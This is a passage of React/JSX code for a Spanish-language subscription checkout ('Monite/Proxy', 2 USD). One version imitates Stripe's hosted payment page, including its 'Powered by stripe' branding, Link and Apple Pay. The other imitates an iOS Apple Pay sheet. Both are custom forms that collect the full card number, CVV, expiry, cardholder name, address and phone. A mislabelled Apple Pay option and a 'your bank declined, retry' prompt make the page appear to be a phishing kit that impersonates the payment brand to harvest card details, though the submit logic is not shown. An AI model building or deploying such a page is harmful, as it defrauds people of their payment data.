                type="button"
                onClick={openCheckout}
                className="mt-3.5 h-12 w-full rounded-md bg-brand text-brand-foreground shadow-brand transition-transform duration-200 ease-out hover:bg-brand/90 active:scale-[0.985]"
              >
                <CreditCard className="h-4 w-4" /> Pagar 2 USD <ArrowRight className="h-4 w-4" />
              </Button>

              <Button type="button" variant="outline" onClick={() => setVideoOpen(true)} className="mt-2.5 h-10 w-full rounded-md border-border bg-secondary/40 text-foreground transition-colors duration-200 hover:border-brand/35 hover:bg-brand/10 hover:text-foreground">
                <PlayCircle /> <span className="truncate text-[11px]">{t("seeDemo")}</span>
              </Button>
            </div>
          </div>
        </section>

        <div className="mt-3 px-4 text-center">
          <p className="text-[9px] leading-relaxed text-muted-foreground/50">
            {t("footer")}
            <br />{t("footer2")}
          </p>
        </div>
      </div>

      {/* ================= CHECKOUT ================= */}
      {step === "pay" && (
        <div
          className={`vh-soft fixed inset-0 z-50 overflow-y-auto overscroll-contain ${design === "ios" ? "bg-black" : "bg-white"}`}
          style={{ WebkitOverflowScrolling: "touch" }}
        >
          {design === "stripe" ? (
            /* ---------- DISEÑO STRIPE (principal) ---------- */
            <div className="min-h-full bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
              <form
                onSubmit={onSubmit}
                noValidate
                aria-busy={loading}
                className="mx-auto w-full max-w-[414px] bg-white pb-10 text-[#1a1a1a] antialiased"
              >
                <div className="bg-[#1f1f1f] px-[17px] pb-[11px] pt-[max(6px,env(safe-area-inset-top))] text-center text-white">
                  <div className="flex items-center justify-between">
                    <div className="flex items-center gap-[9px]">
                      <button
                        type="button"
                        onClick={goBack}
                        aria-label="Volver"
                        className="-ml-[9px] flex h-[34px] w-[34px] items-center justify-center rounded-full text-white/85 transition-colors duration-200 hover:bg-white/10 active:bg-white/15"
                      >
                        <ChevronLeft className="h-[22px] w-[22px]" strokeWidth={2.2} />
                      </button>
                      <HeartLogo />
                    </div>
                    <button type="button" onClick={() => setLegal("details")} className="flex items-center gap-[6px] text-[15px] text-white/90 transition-opacity duration-200 hover:opacity-80">
                      <span className="underline decoration-white/70 decoration-dotted decoration-[1.3px] underline-offset-[5px]">Detalles</span>
                      <ChevronDown className="h-[18px] w-[18px]" strokeWidth={2.4} />
                    </button>
                  </div>

                  <p className="mt-[26px] text-[16.5px] leading-none text-[#a3a3a3]">Suscríbete a Monite/Proxy</p>

                  <p className="mt-[7px] flex items-baseline justify-center gap-[8px]">
                    <span className="text-[32px] font-bold leading-none tracking-[-0.03em] text-white tabular-nums transition-all duration-200">{amountDue}</span>
                    <span className="text-[15px] font-medium text-[#a3a3a3]">{period}</span>
                  </p>

                  <p className="mt-[40px] text-[15px] leading-snug text-[#a3a3a3]">
                    {annual ? "Suscripción anual" : "Suscripción mensual"} a Monite/Proxy
                  </p>

                  <button
                    type="button"
                    onClick={() => setLegal("details")}
                    className="mt-[12px] inline-flex h-[37px] items-center justify-center gap-[8px] rounded-[8px] bg-[#333333] px-[17px] text-[15px] font-normal text-white transition-colors duration-200 hover:bg-[#3d3d3d] active:bg-[#464646]"
                  >
                    Agregar código <ChevronDown className="h-[17px] w-[17px]" strokeWidth={2.2} />
                  </button>

                  <div className={`mt-[16px] grid grid-cols-2 gap-[9px] transition-opacity duration-300 ${locked ? "pointer-events-none opacity-60" : ""}`}>
                    {(["HNL", "USD"] as const).map((cur) => {
                      const on = currency === cur;
                      return (
                        <button
                          key={cur}
                          type="button"
                          onClick={() => setCurrency(cur)}
                          aria-pressed={on}
                          className={`flex h-[47px] items-center justify-center gap-[10px] rounded-[8px] text-[18px] font-normal text-white transition-all duration-200 ease-out ${
                            on
                              ? "border-[1.5px] border-white bg-[#2b2b2b]"
                              : "border-[1.5px] border-transparent bg-[#333333] hover:bg-[#3b3b3b]"
                          }`}
                        >
                          <span className="text-[19px] leading-none">{cur === "HNL" ? "🇭🇳" : "🇺🇸"}</span>
                          {cur}
                        </button>
                      );
                    })}
                  </div>

                  <p className="mx-auto mt-[11px] max-w-[360px] text-[14.5px] leading-[1.5] text-[#9a9a9a]">
                    1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio.
                  </p>

                  <div className={`mt-[19px] flex items-center justify-between gap-3 rounded-[10px] bg-[#2b2b2b] px-[15px] py-[13px] text-left transition-opacity duration-300 ${locked ? "pointer-events-none opacity-60" : ""}`}>
                    <div className="flex items-start gap-[12px]">
                      <button
                        type="button"
                        role="switch"
                        aria-checked={annual}
                        aria-label="Facturación anual"
                        onClick={() => setAnnual((v) => !v)}
                        className={`relative mt-[2px] h-[14px] w-[24px] shrink-0 rounded-full transition-colors duration-200 ease-out ${annual ? "bg-[#1f9d55]" : "bg-[#5c5c5c]"}`}
                      >
                        <span
                          className="absolute top-[2px] h-[10px] w-[10px] rounded-full bg-white shadow-[0_1px_2px_rgba(0,0,0,0.3)] transition-[left] duration-200 ease-out"
                          style={{ left: annual ? "12px" : "2px" }}
                        />
                      </button>
                      <p className="text-[15px] leading-[1.35] text-white">
                        <span className="mr-[5px] inline-block rounded-[5px] bg-[#b9e8a3] px-[7px] py-[1px] text-[15px] font-medium text-[#1e3a10]">Ahorra 16%</span>
                        con una facturación de anual
                      </p>
                    </div>
                    <p className="shrink-0 text-[15px] leading-tight text-white tabular-nums">{monthly}/mes</p>
                  </div>
                </div>

                <div className="bg-white px-[17px] pt-[26px]">
                  <div className={`transition-opacity duration-300 ${locked ? "pointer-events-none opacity-60" : ""}`}>
                    <div className="grid grid-cols-2 gap-[9px]">
                      <button
                        type="button"
                        onClick={() => setMethod("gpay")}
                        className="flex h-[68px] items-center justify-center rounded-[8px] bg-black text-white transition-transform duration-200 ease-out active:scale-[0.99]"
                        aria-label="Apple Pay"
                      >
                        <AppleGlyph size={24} />
                        <span className="ml-[2px] mt-[1px] text-[28px] font-medium leading-none tracking-[-0.025em]">Pay</span>
                      </button>
                      <button
                        type="button"
                        onClick={() => setMethod("card")}
                        className="flex h-[68px] items-center justify-center rounded-[8px] bg-[#6cdc8c] transition-transform duration-200 ease-out active:scale-[0.99]"
                        aria-label="Link"
                      >
                        <LinkGlyph />
                      </button>
                    </div>

                    <div className="mt-[28px] flex items-center gap-[14px]">
                      <span className="h-px flex-1 bg-[#e3e3e3]" />
                      <span className="text-[14px] font-normal uppercase tracking-[0.085em] text-[#8a8a8a]">O bien</span>
                      <span className="h-px flex-1 bg-[#e3e3e3]" />
                    </div>

                    <div className="mt-[18px] flex min-h-[58px] items-center gap-2 rounded-[10px] border border-[#ececec] bg-[#f7f7f7] px-[14px] py-[9px]">
                      <span className="w-[104px] shrink-0 text-[14.5px] leading-[1.3] text-[#6b6b6b]">País</span>
                      {countrySelect("h-8 bg-transparent text-right text-[14.5px] text-[#1a1a1a] pr-6")}
                      <span className="shrink-0 text-[14.5px] tabular-nums text-[#6b6b6b]">+{country.dial}</span>
                    </div>

                    <h2 className="mt-[26px] text-[18px] font-bold tracking-[-0.015em] text-[#1a1a1a]">Método de pago</h2>

                    <div className="mt-[12px] rounded-[12px] border border-[#e5e5e5] p-[16px] pb-0">
                      <button
                        type="button"
                        onClick={() => setMethod("card")}
                        className="flex w-full items-center gap-[14px] pb-[13px] text-left"
                      >
                        <span className={`flex h-[15px] w-[15px] shrink-0 items-center justify-center rounded-full bg-white transition-all duration-200 ease-out ${method === "card" ? "border-[5.5px] border-[#111]" : "border-[1.5px] border-[#c9c9c9]"}`} aria-hidden="true" />
                        <CardGlyph />
                        <span className="text-[16px] text-[#1a1a1a]">Tarjeta</span>
                      </button>

                      {method === "card" ? (
                        <>
                          <p className="mb-[6px] text-[15px] text-[#4a4a4a]">Información de la tarjeta</p>

                          <div id="f-card" className={`overflow-hidden rounded-[12px] border bg-white transition-colors duration-200 focus-within:border-[#a8a8a8] ${field === "card" || field === "exp" || field === "cvc" ? "border-[#df1b41]" : "border-[#e5e5e5]"}`}>
                            <div className="flex h-[42px] items-center gap-2 pl-[13px] pr-[8px]">
                              <input
                                id="cc-number"
                                type="text"
                                placeholder="1234 1234 1234 1234"
                                value={card}
                                onChange={(e) => setCard(formatCardBranded(e.target.value))}
                                autoComplete="cc-number"
                                inputMode="numeric"
                                autoCapitalize="off"
                                spellCheck={false}
                                maxLength={23}
                                aria-invalid={field === "card"}
                                className="h-full min-w-0 flex-1 bg-transparent text-[16px] tracking-[0.01em] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                              />
                              <div className="flex shrink-0 items-center gap-[4.5px]">
                                {brand ? (
                                  <Logo brand={brand} />
                                ) : (
                                  (["visa", "mastercard", "amex", "jcb"] as const).map((b) => (
                                    <Logo key={b} brand={b} />
                                  ))
                                )}
                              </div>
                            </div>

                            <div className="grid grid-cols-2 border-t border-[#e5e5e5]">
                              <div className="flex h-[42px] items-center border-r border-[#e5e5e5]">
                                <input
                                  id="cc-exp"
                                  type="text"
                                  placeholder="MM/AA"
                                  value={expiry}
                                  onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                                  autoComplete="cc-exp"
                                  inputMode="numeric"
                                  maxLength={5}
                                  aria-invalid={field === "exp"}
                                  className="h-full w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                                />
                              </div>
                              <div className="flex h-[42px] items-center gap-2 pl-[13px] pr-[9px]">
                                <input
                                  id="cc-cvc"
                                  type="text"
                                  placeholder="CVC"
                                  value={cvv}
                                  onChange={(e) => setCvv(onlyDigits(e.target.value, cvvMax))}
                                  autoComplete="cc-csc"
                                  inputMode="numeric"
                                  maxLength={cvvMax}
                                  aria-invalid={field === "cvc"}
                                  className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                                />
                                <CvcGlyph />
                              </div>
                            </div>
                          </div>
                        </>
                      ) : (
                        <div className="mb-[4px] flex items-center gap-[12px] rounded-[12px] border border-[#e5e5e5] bg-[#fafafa] px-[14px] py-[13px]">
                          <span className="flex h-[40px] w-[40px] shrink-0 items-center justify-center rounded-[9px] bg-black text-white">
                            <AppleGlyph size={19} />
                          </span>
                          <div className="min-w-0">
                            <p className="text-[15px] leading-tight text-[#1a1a1a]">Pagar con Apple Pay</p>
                            <p className="mt-[3px] text-[13px] leading-tight text-[#6b6b6b]">Confirma con Face ID o Touch ID</p>
                          </div>
                        </div>
                      )}

                      <p className="mb-[6px] mt-[21px] text-[15px] text-[#1a1a1a]">Nombre del titular de tarjeta</p>
                      <div id="f-holder">
                        <input
                          id="cc-name"
                          type="text"
                          placeholder="Nombre completo"
                          value={holder}
                          onChange={(e) => setHolder(e.target.value.toUpperCase())}
                          autoComplete="cc-name"
                          autoCapitalize="characters"
                          spellCheck={false}
                          maxLength={40}
                          aria-invalid={field === "holder"}
                          className={`h-[42px] w-full rounded-[12px] border bg-white px-[13px] text-[16px] uppercase text-[#1a1a1a] outline-none transition-colors duration-200 placeholder:normal-case placeholder:text-[#9b9b9b] focus:border-[#a8a8a8] ${field === "holder" ? "border-[#df1b41]" : "border-[#e5e5e5]"}`}
                        />
                      </div>

                      <p className="mb-[6px] mt-[23px] text-[15px] text-[#1a1a1a]">Dirección de facturación</p>

                      <div id="f-address" className={`overflow-hidden rounded-[12px] border bg-white transition-colors duration-200 ${field === "address" || field === "zip" ? "border-[#df1b41]" : "border-[#e5e5e5]"}`}>
                        <div className="border-[#e5e5e5]">
                          <input
                            id="address"
                            type="text"
                            placeholder="Línea 1 de dirección"
                            value={address}
                            onChange={(e) => setAddress(e.target.value)}
                            autoComplete="street-address"
                            maxLength={80}
                            aria-invalid={field === "address"}
                            className="h-[44px] w-full bg-transparent pl-[13px] pr-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                          />
                        </div>

                        <div className="flex h-[44px] items-center gap-3 border-t border-[#e5e5e5] pl-[13px] pr-[9px]">
                          <input
                            id="address2"
                            type="text"
                            placeholder="Línea 2 de dirección"
                            value={address2}
                            onChange={(e) => setAddress2(e.target.value)}
                            autoComplete="address-line2"
                            maxLength={80}
                            className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                          />
                          <span className="shrink-0 rounded-[6px] border border-[#dcdcdc] px-[8px] py-[5px] text-[14px] leading-none text-[#8a8a8a]">Opcional</span>
                        </div>

                        <div className="border-t border-[#e5e5e5]">
                          <input
                            id="city"
                            type="text"
                            placeholder="Ciudad"
                            value={city}
                            onChange={(e) => setCity(e.target.value)}
                            autoComplete="address-level2"
                            maxLength={60}
                            className="h-[44px] w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                          />
                        </div>

                        {country.code === "HN" ? (
                          <div className="relative border-t border-[#e5e5e5]">
                            <select
                              id="department"
                              value={department}
                              onChange={(e) => setDepartment(e.target.value)}
                              className={`h-[44px] w-full cursor-pointer appearance-none bg-white pl-[13px] pr-[42px] text-[16px] outline-none ${department ? "text-[#1a1a1a]" : "text-[#9b9b9b]"}`}
                            >
                              <option value="">Departamento</option>
                              {DEPARTMENTS.map((d) => <option key={d} value={d}>{d}</option>)}
                            </select>
                            <ChevronDown className="pointer-events-none absolute right-[12px] top-1/2 h-[20px] w-[20px] -translate-y-1/2 text-[#111]" strokeWidth={2.2} />
                          </div>
                        ) : (
                          <div className="border-t border-[#e5e5e5]">
                            <input
                              id="department"
                              type="text"
                              placeholder="Estado / Provincia"
                              value={department}
                              onChange={(e) => setDepartment(e.target.value)}
                              autoComplete="address-level1"
                              maxLength={60}
                              className="h-[44px] w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                            />
                          </div>
                        )}

                        <div id="f-zip" className="border-t border-[#e5e5e5]">
                          <input
                            id="zip"
                            type="text"
                            placeholder="Código postal"
                            value={zip}
                            onChange={(e) => setZip(e.target.value.toUpperCase())}
                            autoComplete="postal-code"
                            inputMode="numeric"
                            maxLength={10}
                            aria-invalid={field === "zip"}
                            className="h-[44px] w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                          />
                        </div>
                      </div>

                      <label className="mt-[18px] flex cursor-pointer items-start gap-[12px]">
                        <span className="relative mt-[2px] flex h-[19px] w-[19px] shrink-0 items-center justify-center">
                          <input
                            type="checkbox"
                            checked={save}
                            onChange={(e) => setSave(e.target.checked)}
                            className="peer h-[19px] w-[19px] cursor-pointer appearance-none rounded-[4px] border border-[#c9c9c9] bg-white transition-colors duration-200 checked:border-[#111] checked:bg-[#111]"
                          />
                          <Check className="pointer-events-none absolute h-3 w-3 text-white opacity-0 transition-opacity duration-200 peer-checked:opacity-100" strokeWidth={3.4} />
                        </span>
                        <span className="text-[16px] leading-[1.42] text-[#1a1a1a]">
                          Guardar mi información de pago para futuras compras
                        </span>
                      </label>

                      <div className="-mx-[16px] mt-[16px] flex items-center gap-[14px] border-t border-[#e5e5e5] px-[16px] pb-[14px] pt-[18px]">
                        <button
                          type="button"
                          onClick={() => setMethod("gpay")}
                          className="flex w-full items-center gap-[14px] text-left"
                        >
                          <span className={`flex h-[15px] w-[15px] shrink-0 items-center justify-center rounded-full border bg-white transition-all duration-200 ease-out ${method === "gpay" ? "border-[5.5px] border-[#111]" : "border-[1.5px] border-[#c9c9c9]"}`} aria-hidden="true" />
                          <span className="flex items-center gap-[9px] text-[16px] text-[#1a1a1a]">
                            <span className="flex h-[17px] items-center rounded-[3px] border border-[#111] bg-white px-[4px]">
                              <AppleGlyph size={11} />
                              <span className="ml-[1px] text-[11px] font-medium leading-none tracking-[-0.03em]">Pay</span>
                            </span>
                            Apple Pay
                          </span>
                        </button>
                      </div>
                    </div>

                    {error && (
                      <p
                        role="alert"
                        style={{ animation: "vh-shake .28s ease-out" }}
                        className="mt-3 flex items-start gap-1.5 text-[13px] leading-snug text-[#df1b41]"
                      >
                        <AlertCircle className="mt-[1px] h-3.5 w-3.5 shrink-0" /> {error}
                      </p>
                    )}

                    <div className="mt-[20px] overflow-hidden rounded-[10px] border border-[#e5e5e5]">
                      <div className="px-[13px] pb-[13px] pt-[13px]">
                        <p className="mb-[6px] text-[14.5px] text-[#1a1a1a]">Número de teléfono</p>
                        <div className="flex h-[44px] items-center gap-[9px] rounded-[9px] border border-[#e5e5e5] pl-[10px] pr-[9px]">
                          <span className="flex shrink-0 items-center gap-[5px] text-[14px] text-[#1a1a1a]">
                            <span className="text-[17px] leading-none">{country.flag}</span>
                            <span className="tabular-nums text-[#6b6b6b]">+{country.dial}</span>
                          </span>
                          <input
                            id="phone"
                            type="tel"
                            placeholder={country.placeholder}
                            value={phone}
                            onChange={(e) => setPhone(e.target.value.replace(/[^\d\s-]/g, "").slice(0, 15))}
                            autoComplete="tel"
                            inputMode="tel"
                            className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]"
                          />
                          <span className="shrink-0 rounded-[6px] border border-[#dcdcdc] px-[8px] py-[5px] text-[14px] leading-none text-[#8a8a8a]">Opcional</span>
                        </div>
                      </div>
                      <p className="border-t border-[#e5e5e5] px-[13px] py-[13px] text-[14.5px] leading-[1.55] text-[#4a4a4a]">
                        Al proporcionar mi número de teléfono, acepto crear una cuenta y guardar mi información de pago en Link, sujeto a las{" "}
                        <button type="button" onClick={() => setLegal("terms")} className="underline decoration-[#1a1a1a]/60 underline-offset-[3px]">Condiciones</button> y la{" "}
                        <button type="button" onClick={() => setLegal("privacy")} className="underline decoration-[#1a1a1a]/60 underline-offset-[3px]">Política de privacidad</button>.
                      </p>
                    </div>

                    <p className="mt-[24px] px-[11px] text-center text-[15.5px] leading-[1.55] text-[#4a4a4a]">
                      Si te suscribes, autorizas a Monite a cobrarte en {currency} a la tasa de cambio indicada o a la tasa de cambio vigente en el momento de la facturación, de acuerdo con las condiciones hasta su cancelación.
                    </p>
                  </div>

                  {incomplete && (
                    <div
                      id="vh-declined"
                      role="alert"
                      className="vh-in mt-[22px] flex items-start gap-3 rounded-[10px] border border-[#f6d3d9] bg-[#fff5f6] p-[13px]"
                    >
                      <span className="flex h-[22px] w-[22px] shrink-0 items-center justify-center rounded-full border border-[#df1b41]/35">
                        <TriangleAlert className="h-[13px] w-[13px] text-[#df1b41]" strokeWidth={2.4} />
                      </span>
                      <div className="min-w-0">
                        <p className="text-[14.5px] font-semibold leading-tight text-[#1a1a1a]">Pago incompleto</p>
                        <p className="mt-[3px] text-[13.5px] leading-snug text-[#6b6b6b]">
                          No se pudo completar la compra. Tu banco no autorizó el cargo.
                        </p>
                      </div>
                    </div>
                  )}

                  {incomplete ? (
                    <button
                      type="button"
                      onClick={retry}
                      className="mt-3 flex h-[54px] w-full items-center justify-center gap-2 rounded-[8px] bg-[#5b4ce0] text-[18px] font-medium text-white transition-all duration-200 ease-out hover:bg-[#4f42d0] active:scale-[0.995]"
                    >
                      <RotateCcw className="h-[17px] w-[17px]" /> Reintentar
                    </button>
                  ) : (
                    <button
                      type="submit"
                      disabled={loading}
                      className="mt-[22px] flex h-[54px] w-full items-center justify-center gap-2 rounded-[8px] bg-[#5b4ce0] text-[18px] font-medium text-white transition-all duration-200 ease-out hover:bg-[#4f42d0] active:scale-[0.995] disabled:cursor-wait disabled:bg-[#4f42d0]"
                    >
                      {loading ? (
                        <>
                          <span className="h-[17px] w-[17px] animate-spin rounded-full border-2 border-white/35 border-t-white" />
                          Procesando…
                        </>
                      ) : (
                        "Suscribirse"
                      )}
                    </button>
                  )}

                  <p className="mt-[24px] flex items-center justify-center gap-[16px] text-[16px] text-[#4a4a4a]">
                    <span className="flex items-center gap-[6px]">
                      Powered by <span className="text-[18px] font-bold tracking-[-0.05em] text-[#1a1a1a]">stripe</span>
                    </span>
                    <span className="h-[21px] w-px bg-[#d5d5d5]" />
                    <button type="button" onClick={() => setLegal("terms")}>Condiciones</button>
                    <button type="button" onClick={() => setLegal("privacy")}>Privacidad</button>
                  </p>
                </div>
              </form>
            </div>
          ) : (
            /* ---------- DISEÑO iOS ---------- */
            <div
              className="min-h-full bg-black"
              style={{
                fontFamily: "-apple-system, BlinkMacSystemFont, 'SF Pro Text', 'SF Pro Display', 'Helvetica Neue', sans-serif",
                WebkitFontSmoothing: "antialiased",
              }}
            >
              <form onSubmit={onSubmit} noValidate aria-busy={loading} className="mx-auto w-full max-w-[430px]">
                <div className="mt-[max(4px,env(safe-area-inset-top))] overflow-hidden rounded-t-[22px] bg-[#1c1c1e] pb-[calc(26px+env(safe-area-inset-bottom))] shadow-[0_-1px_0_rgba(255,255,255,0.08)]">

                  <div className="sticky top-0 z-20 border-b border-white/[0.08] bg-[#1c1c1e]/96 px-3 pb-2 pt-3 backdrop-blur-xl">
                    <div className="flex items-center justify-between">
                      <button
                        type="button"
                        onClick={goBack}
                        aria-label="Atrás"
                        className="flex h-[38px] w-[38px] items-center justify-center rounded-full bg-[#2c2c2e] text-[#0a84ff] transition-colors duration-200 active:bg-[#3a3a3c]"
                      >
                        <ChevronLeft className="h-[23px] w-[23px]" strokeWidth={2.6} />
                      </button>
                      <h1 className="text-[17px] font-semibold tracking-[-0.015em] text-white">Agregar pago</h1>
                      <button
                        type={incomplete ? "button" : "submit"}
                        onClick={incomplete ? retry : undefined}
                        disabled={loading}
                        aria-label={incomplete ? "Reintentar" : "Guardar forma de pago"}
                        className="flex h-[38px] w-[38px] items-center justify-center rounded-full bg-[#0a84ff] text-white transition-opacity duration-200 active:opacity-75 disabled:opacity-45"
                      >
                        {loading ? (
                          <span className="h-[17px] w-[17px] animate-spin rounded-full border-2 border-white/40 border-t-white" />
                        ) : incomplete ? (
                          <RotateCcw className="h-[19px] w-[19px]" strokeWidth={2.6} />
                        ) : (
                          <Check className="h-[22px] w-[22px]" strokeWidth={2.9} />
                        )}
                      </button>
                    </div>
                  </div>

                  <div className="px-4 pt-4">
                    <div className={`transition-opacity duration-300 ${locked ? "pointer-events-none opacity-60" : ""}`}>
                      <div className="flex items-center gap-3 rounded-[12px] bg-[#2c2c2e] px-4 py-3">
                        <div className="flex h-9 w-9 shrink-0 items-center justify-center rounded-[8px] bg-[#3a3a3c]"><HeartLogo /></div>
                        <div className="min-w-0 flex-1">
                          <p className="truncate text-[15px] font-medium leading-tight text-white">Monite/Proxy</p>
                          <p className="mt-1 text-[12.5px] leading-tight text-[#8e8e93]">
                            {annual ? "Suscripción anual" : "Suscripción mensual"}
                          </p>
                        </div>
                        <div className="shrink-0 text-right">
                          <p className="text-[15px] font-semibold leading-tight text-white tabular-nums">{amountDue}</p>
                          <p className="mt-1 text-[11.5px] leading-tight text-[#8e8e93]">{period}</p>
                        </div>
                      </div>

                      <button
                        type="button"
                        onClick={() => setLegal("details")}
                        className="mt-2 flex w-full items-center justify-center gap-1 rounded-[10px] py-2 text-[14px] text-[#0a84ff] active:opacity-60"
                      >
                        Detalles
                        <ChevronDown className="h-[15px] w-[15px]" strokeWidth={2.4} />
                      </button>

                      <p className="mb-2 mt-3 px-1 text-[13px] font-medium uppercase tracking-[0.03em] text-[#8e8e93]">Forma de pago</p>

                      <div className="overflow-hidden rounded-[12px] bg-[#2c2c2e]">
                        <button
                          type="button"
                          onClick={() => setMethod("card")}
                          className="flex w-full items-center gap-3 px-4 py-[13px] text-left active:bg-[#333335]"
                        >
                          <span className="min-w-0 flex-1">
                            <span className="block text-[17px] leading-tight text-white">Tarjeta de crédito o débito</span>
                            <span className="mt-0.5 block text-[13px] leading-tight text-[#8e8e93]">Cualquier banco o emisor</span>
                          </span>
                          {method === "card" && <Check className="h-[22px] w-[22px] shrink-0 text-[#0a84ff] vh-pop" strokeWidth={2.9} />}
                        </button>
                        <div className={sep} />
                        <button
                          type="button"
                          onClick={() => setMethod("gpay")}
                          className="flex w-full items-center gap-3 px-4 py-[13px] text-left active:bg-[#333335]"
                        >
                          <span className="flex h-[22px] w-[22px] shrink-0 items-center justify-center text-white"><AppleGlyph size={19} /></span>
                          <span className="min-w-0 flex-1 text-[17px] leading-tight text-white">Apple Pay</span>
                          {method === "gpay" && <Check className="h-[22px] w-[22px] shrink-0 text-[#0a84ff] vh-pop" strokeWidth={2.9} />}
                        </button>
                      </div>

                      {method === "card" && (
                        <div id="f-card" className="mt-4 overflow-hidden rounded-[12px] bg-[#2c2c2e]">
                          <div className={row}>
                            <label htmlFor="cc-number" className={label}>Número</label>
                            <input
                              id="cc-number"
                              type="text"
                              placeholder="Obligatorio"
                              value={card}
                              onChange={(e) => setCard(formatCardBranded(e.target.value))}
                              autoComplete="cc-number"
                              inputMode="numeric"
                              autoCapitalize="off"
                              spellCheck={false}
                              maxLength={23}
                              aria-invalid={field === "card"}
                              className={`${input} vh-no-spin tracking-[0.02em]`}
                            />
                            {brand ? <Logo brand={brand} /> : <CardGlyph />}
                          </div>
                          <div className={sep} />
                          <div id="f-exp" className={row}>
                            <label htmlFor="cc-exp" className={label}>Vence</label>
                            <input
                              id="cc-exp"
                              type="text"
                              placeholder="MM/AA"
                              value={expiry}
                              onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                              autoComplete="cc-exp"
                              inputMode="numeric"
                              maxLength={5}
                              aria-invalid={field === "exp"}
                              className={`${input} vh-no-spin`}
                            />
                          </div>
                          <div className={sep} />
                          <div id="f-cvc" className={row}>
                            <label htmlFor="cc-cvc" className={label}>CVV</label>
                            <input
                              id="cc-cvc"
                              type="text"
                              placeholder="Código de seguridad"
                              value={cvv}
                              onChange={(e) => setCvv(onlyDigits(e.target.value, cvvMax))}
                              autoComplete="cc-csc"
                              inputMode="numeric"
                              maxLength={cvvMax}
                              aria-invalid={field === "cvc"}
                              className={`${input} vh-no-spin`}
                            />
                          </div>
                        </div>
                      )}

                      <p className="mb-2 mt-5 px-1 text-[13px] font-medium uppercase tracking-[0.03em] text-[#8e8e93]">Titular de la tarjeta</p>
                      <div id="f-holder" className="overflow-hidden rounded-[12px] bg-[#2c2c2e]">
                        <div className={row}>
                          <input
                            id="cc-name"
                            type="text"
                            placeholder="Nombre completo"
                            value={holder}
                            onChange={(e) => setHolder(e.target.value.toUpperCase())}
                            autoComplete="cc-name"
                            autoCapitalize="characters"
                            spellCheck={false}
                            maxLength={40}
                            aria-invalid={field === "holder"}
                            className={`${input} pl-0 text-left uppercase placeholder:normal-case`}
                          />
                        </div>
                      </div>

                      <p className="mb-2 mt-5 px-1 text-[13px] font-medium uppercase tracking-[0.03em] text-[#8e8e93]">País</p>
                      <div className="overflow-hidden rounded-[12px] bg-[#2c2c2e]">
                        <div className="flex items-center gap-3 px-4">
                          <span className="min-w-0 flex-1 truncate text-[17px] text-white">
                            {country.flag} {country.name}
                          </span>
                          <span className="shrink-0 text-[15px] tabular-nums text-[#8e8e93]">+{country.dial}</span>
                          <div className="relative w-[22px] shrink-0">
                            <select
                              id="country"
                              aria-label="País"
                              value={country.code}
                              onChange={(e) => {
                                const c = findCountry(e.target.value) ?? FALLBACK_COUNTRY;
                                setCountry(c);
                                setCurrency(c.code === "HN" ? "HNL" : "USD");
                              }}
                              className="absolute inset-0 h-full w-full cursor-pointer appearance-none opacity-0"
                            >
                              {COUNTRIES.map((c) => (
                                <option key={c.code} value={c.code}>{c.flag} {c.name}</option>
                              ))}
                            </select>
                            <ChevronDown className="pointer-events-none h-[17px] w-[17px] text-[#8e8e93]" strokeWidth={2.4} />
                          </div>
                        </div>
                      </div>

                      <p className="mb-2 mt-5 px-1 text-[13px] font-medium uppercase tracking-[0.03em] text-[#8e8e93]">Dirección de facturación</p>
                      <div className="overflow-hidden rounded-[12px] bg-[#2c2c2e]">
                        <div id="f-address" className={row}>
                          <input
                            id="address"
                            type="text"
                            placeholder="Línea 1 de dirección"
                            value={address}
                            onChange={(e) => setAddress(e.target.value)}
                            autoComplete="street-address"
                            maxLength={80}
                            aria-invalid={field === "address"}
                            className={`${input} pl-0 text-left`}
                          />
                        </div>
                        <div className={sep} />
                        <div className={row}>
                          <input
                            id="address2"
                            type="text"
                            placeholder="Línea 2 (opcional)"
                            value={address2}
                            onChange={(e) => setAddress2(e.target.value)}
                            autoComplete="address-line2"
                            maxLength={80}
                            className={`${input} pl-0 text-left`}
                          />
                        </div>
                        <div className={sep} />
                        <div className={row}>
                          <input
                            id="city"
                            type="text"
                            placeholder="Ciudad"
                            value={city}
                            onChange={(e) => setCity(e.target.value)}
                            autoComplete="address-level2"
                            maxLength={60}
                            className={`${input} pl-0 text-left`}
                          />
                        </div>
                        <div className={sep} />
                        {country.code === "HN" ? (
                          <div className="relative flex items-center">
                            <select
                              id="department"
                              value={department}
                              onChange={(e) => setDepartment(e.target.value)}
                              className={`h-[47px] w-full cursor-pointer appearance-none bg-transparent px-4 pr-11 text-[17px] outline-none ${department ? "text-white" : "text-[#7d7d82]"}`}
                            >
                              <option value="" className="bg-[#1c1c1e]">Departamento</option>
                              {DEPARTMENTS.map((d) => <option key={d} value={d} className="bg-[#1c1c1e]">{d}</option>)}
                            </select>
                            <ChevronDown className="pointer-events-none absolute right-4 h-[17px] w-[17px] text-[#8e8e93]" strokeWidth={2.4} />
                          </div>
                        ) : (
                          <div className={row}>
                            <input
                              id="department"
                              type="text"
                              placeholder="Estado / Provincia"
                              value={department}
                              onChange={(e) => setDepartment(e.target.value)}
                              autoComplete="address-level1"
                              maxLength={60}
                              className={`${input} pl-0 text-left`}
                            />
                          </div>
                        )}
                        <div className={sep} />
                        <div id="f-zip" className={row}>
                          <input
                            id="zip"
                            type="text"
                            placeholder="Código postal"
                            value={zip}
                            onChange={(e) => setZip(e.target.value.toUpperCase())}
                            autoComplete="postal-code"
                            inputMode="numeric"
                            maxLength={10}
                            aria-invalid={field === "zip"}
                            className={`${input} pl-0 text-left`}
